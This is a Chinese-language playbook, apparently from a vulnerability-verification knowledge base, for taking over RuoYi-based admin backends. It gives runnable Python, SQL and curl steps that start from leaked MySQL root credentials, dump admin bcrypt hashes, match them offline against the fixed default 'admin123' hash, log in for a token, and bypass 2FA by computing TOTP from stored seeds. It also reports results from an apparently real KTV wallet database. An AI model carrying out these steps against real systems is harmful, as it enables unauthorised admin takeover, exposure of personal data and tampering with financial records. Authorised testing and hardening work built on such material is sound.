# RuoYi 系 sys_user bcrypt 哈希 → 默认口令 admin123 → 后台接管

> 核心洞察：**bcrypt 是不可逆的，但只要目标是 RuoYi 系，出厂的默认超管哈希是公开固定的那一串**。
> 所以「拿到管理员哈希」这件事在 RuoYi 上常常等价于「拿到明文口令 admin123」，而且可以在本地零请求验证。
> 第一跳通常是源码/配置泄露的 MySQL root@% 口令——两者叠加就是「数据库读写 + 管理后台接管」双 critical。

---

## 0. 前置条件

| 项 | 要求 |
|---|---|
| 凭据 | MySQL 超级账号口令（root 或等效），来源通常为公开仓 `application-dev.yml` / `docker-compose.dev.yml` / `.env` |
| 网络 | 执行机能直连 3306；账号 host 为 `%` 或含执行机出口段 |
| 客户端 | `python3` + `pymysql`（`pip install pymysql cryptography`）+ `bcrypt` |
| 目标侧 | 后台为 RuoYi/若依或仿写（账号表 `sys_user`，口令字段 `pass_word`） |
| 后台端口 | 若后台端口不可达，本方法仍能完成「口令面」定性（见第 5 节） |

---

## 1. 认证面定性（10 秒）

```python
import pymysql
c = pymysql.connect(host='<DB_HOST>', port=3306, user='root', password='<REDACTED>',
                    connect_timeout=8, charset='utf8mb4')
q = c.cursor()
q.execute("select version(), current_user(), @@hostname")
print(q.fetchone())
q.execute("show databases")
print([r[0] for r in q.fetchall()])
```

**判据**：`current_user() = root@%`，且业务库（本例 `live_ktv`）出现在库列表里。

> 凭据原值一律用 `<REDACTED>` 记录，只写「来源文件 + 字段名」，不写明文。

失败分层：

| 现象 | 含义 | 处理 |
|---|---|---|
| `Host 'x.x.x.x' is not allowed to connect` | 来源 IP 白名单，认证未开始 | 换出口再试，≥2 出口交叉 |
| `1045 Access denied` | 口令/账号真的不对 | 回源头找正确凭据，别拿它做口令强度验证 |
| `caching_sha2_password` 报错 | 客户端缺 `cryptography` | `pip install cryptography` |
| 超时 / RST | 端口被防火墙丢包或实例下线 | 同主机 Web 端口取 200 做阳性对照，避免误判「整体下线」 |

**多实例必测**：同一运营方常把同口令复制到多台。每台单独取 `current_user()` + `SHOW GRANTS` 作为独立证据。

---

## 2. 定位管理员表（RuoYi 字段特征）

```sql
SELECT COLUMN_NAME FROM information_schema.columns
WHERE table_schema='live_ktv' AND table_name='sys_user';

SELECT user_id, login_account, nick_name, pass_word, google_secret,
       login_time, login_ip, status
FROM live_ktv.sys_user
ORDER BY user_id;
```

RuoYi 系 `sys_user` 的辨识字段：

- `user_id`（超管恒为 1）、`login_account` / `user_name`、`nick_name`（常是「超级管理员」）
- `pass_word`：`$2a$10$...` / `$2b$10$...` = **bcrypt**（不是 MD5、不是加盐 SHA256）
- `google_secret`：RuoYi 的 TOTP 种子列；**为 NULL / 空串 ⇒ 无第二因子**
- `login_time` / `login_ip` / `status`：判断该账号是否活跃在用（`status=0` 在若依里通常是「正常」）
- 审计表：`sys_login_info`、`sys_oper_log`

---

## 3. 离线判定默认口令（本条的关键一步）

RuoYi 官方 `ruoyi.sql` 里内置超管 admin 的哈希是固定的，明文就是 `admin123`：

```
$2a$10$7JB720yubVSZvUI0rEqK/.VqGOZTH.ulu33dHOiBE8ByOhJIrdAu2
```

```bash
pip install bcrypt
python3 -c "import bcrypt;print(bcrypt.checkpw(b'admin123', b'\$2a\$10\$7JB720yubVSZvUI0rEqK/.VqGOZTH.ulu33dHOiBE8ByOhJIrdAu2'))"
# True
```

阴性对照必须做（证明不是脚本恒真）：

```bash
python3 -c "
import bcrypt
h=b'\$2a\$10\$7JB720yubVSZvUI0rEqK/.VqGOZTH.ulu33dHOiBE8ByOhJIrdAu2'
for p in (b'123456', b'admin', b'888888', b'admin888'):
    print(p, bcrypt.checkpw(p, h))"
# 全 False
```

复数管理员命中不同口令时，可把常见弱口令列表一次性跑一遍：

```python
import bcrypt
H = b'<pass_word>'                       # 库里那串，注意 bytes
for pwd in ["admin123", "123456", "admin", "admin888", "Admin@123", "ruoyi123"]:
    if bcrypt.checkpw(pwd.encode(), H):
        print("HIT:", pwd); break
```

**判据**：`checkpw(b'admin123', 目标哈希) == True` ⇒ 超管口令即 RuoYi 出厂默认 `admin123`。

> bcrypt 单次校验约几十毫秒（cost=10），字典跑几千条也只要几分钟，比在线喷洒安全得多：不打目标、不触发锁定/验证码/WAF。
> `$2a$` 与 `$2b$` 前缀在 python-bcrypt 里互通，不必转换。

---

## 4. 证据补强：证明该账号真实可用

口令哈希对了还不够，报告里要能说「这个账号现在在被人用」。三条互补证据：

```sql
-- a) 超管自身的最近登录
SELECT user_id, login_account, login_time, login_ip, status FROM live_ktv.sys_user WHERE user_id=1;

-- b) 登录审计
SELECT * FROM live_ktv.sys_login_info ORDER BY login_time DESC LIMIT 20;

-- c) 操作审计：后台真实写操作（最能证明后台权限边界已被跨过）
SELECT * FROM live_ktv.sys_oper_log ORDER BY oper_time DESC LIMIT 20;
```

本条实测中：`admin` 的 `login_time` 为验证当天、`login_ip` 为某境外地址，`sys_oper_log` 里能看到该会话在 `/monitor/job`（定时任务）下创建了任务 —— 这是「后台可执行任意操作、且定时任务是一处现成的脚本落地/持久化面」的直接证据。

---

## 5. 登录后台（后台端口可达时）

RuoYi 默认登录链：

```bash
# 验证码（img 为 base64；识别不了的场景见 kb#9176 的 AJ-Captcha secretKey 明文方案）
curl -sS --noproxy '*' 'http://<BACKEND>:<PORT>/prod-api/captchaImage'

curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"admin123","code":"<CAPTCHA>","uuid":"<UUID>"}' \
  http://<BACKEND>:<PORT>/prod-api/login
# => {"code":200,"msg":"操作成功","token":"eyJ..."}

curl -sS --noproxy '*' -H 'Authorization: Bearer <token>' \
  http://<BACKEND>:<PORT>/prod-api/getInfo      # 角色/权限菜单 = 接管成立
```

后台入口常见形态：`/prod-api`（前端 SPA + 反代）、独立端口（`20100`、`8080`、`8899` 等）、以及只在 loopback 监听（此时需先拿到主机 shell 走 `127.0.0.1`）。

**若后台端口不可达（本例就是这样）**：不要写成「漏洞不成立」。按下面三点定性，并明确标注「登录步骤未由验证方直接复现」：

1. 超管 `pass_word` 哈希离线校验 = 默认 `admin123`；
2. `google_secret` 为 NULL ⇒ 无第二因子；
3. 库内该账号有近期登录记录 + 后台写操作审计（证明账号活跃、有权限）。

---

## 6. 影响面取证（只数不导）

```sql
SELECT COUNT(*) FROM live_ktv.sys_user;                    -- 后台账号数
SELECT COUNT(*) FROM live_ktv.user_info;                   -- 业务用户
SELECT COUNT(*) FROM live_ktv.wallet_info;                 -- 钱包
SELECT COUNT(*) FROM live_ktv.wallet_recharge_record;      -- 充值单
SELECT COUNT(*) FROM live_ktv.wallet_withdrawal_record;    -- 提现单
```

本条实测基数：`sys_user=23`、`user_info=174`、`wallet_info=163`、`wallet_recharge_record=315`、`wallet_withdrawal_record=33`。

报告口径：
- **读** = 数据泄露（Data Exposure）：用户 PII、钱包余额、充值/提现流水、后台账号清单；
- **写** = 数据篡改（Data Tampering）：`root@%` 具备 DDL+DML，可改余额、改订单状态、改管理员口令；
- **后台** = 非预期获取管理后台控制权（用户/钱包/充值提现/巡房等全部 KTV 管理功能）。

写能力取证仍应用 scratch 表（`zz_<rand>_scratch` 五步），绝不直接改业务表，收尾复核无残留。

---

## 7. 常见失败原因

| 现象 | 根因 | 对策 |
|---|---|---|
| `checkpw` 抛 `ValueError: Invalid salt` | 哈希串被截断/多了空白，或该列不是 bcrypt | 原样取列值，`repr()` 看长度；bcrypt 哈希恒为 60 字符 |
| `checkpw` 全 False | 管理员改过口令（非默认） | 换弱口令字典离线跑，别在线喷洒 |
| 哈希前缀是 `$2y$` | PHP 系产出 | python-bcrypt 兼容 `$2y$`，可直接校验 |
| 后台登录 code 200 但 token 调接口 401 | 多端登录互踢 / token 前缀要求 | 重新登录取最新 token；确认是否需要 `Bearer ` 前缀 |
| 后台端口连不上 | 只绑内网 / 安全组只放行反代 | 先确认是否有反代路径（`/prod-api`、`/admin`）；有主机权限则走 `127.0.0.1` |
| 有 `google_secret` 非空 | 开了 2FA | 用 seed 现算 TOTP（见 kb#39557 第 5.2 节），或换未绑定 2FA 的另一个账号 |

---

## 8. 收尾与合规

1. `SELECT` 只在库内统计，PII 不落地明文；报告写字段名 + 行数。
2. 口令、root 凭据、`google_secret` 一律 `<REDACTED>`；bcrypt 哈希可保留（用于指纹比对，本身不可逆且为出厂值）。
3. 任何写入先在 scratch 表验证，业务表零触碰；有改动必须回滚并复核。
4. 后台若已登录，退出并清理会话；不改管理员的真实口令。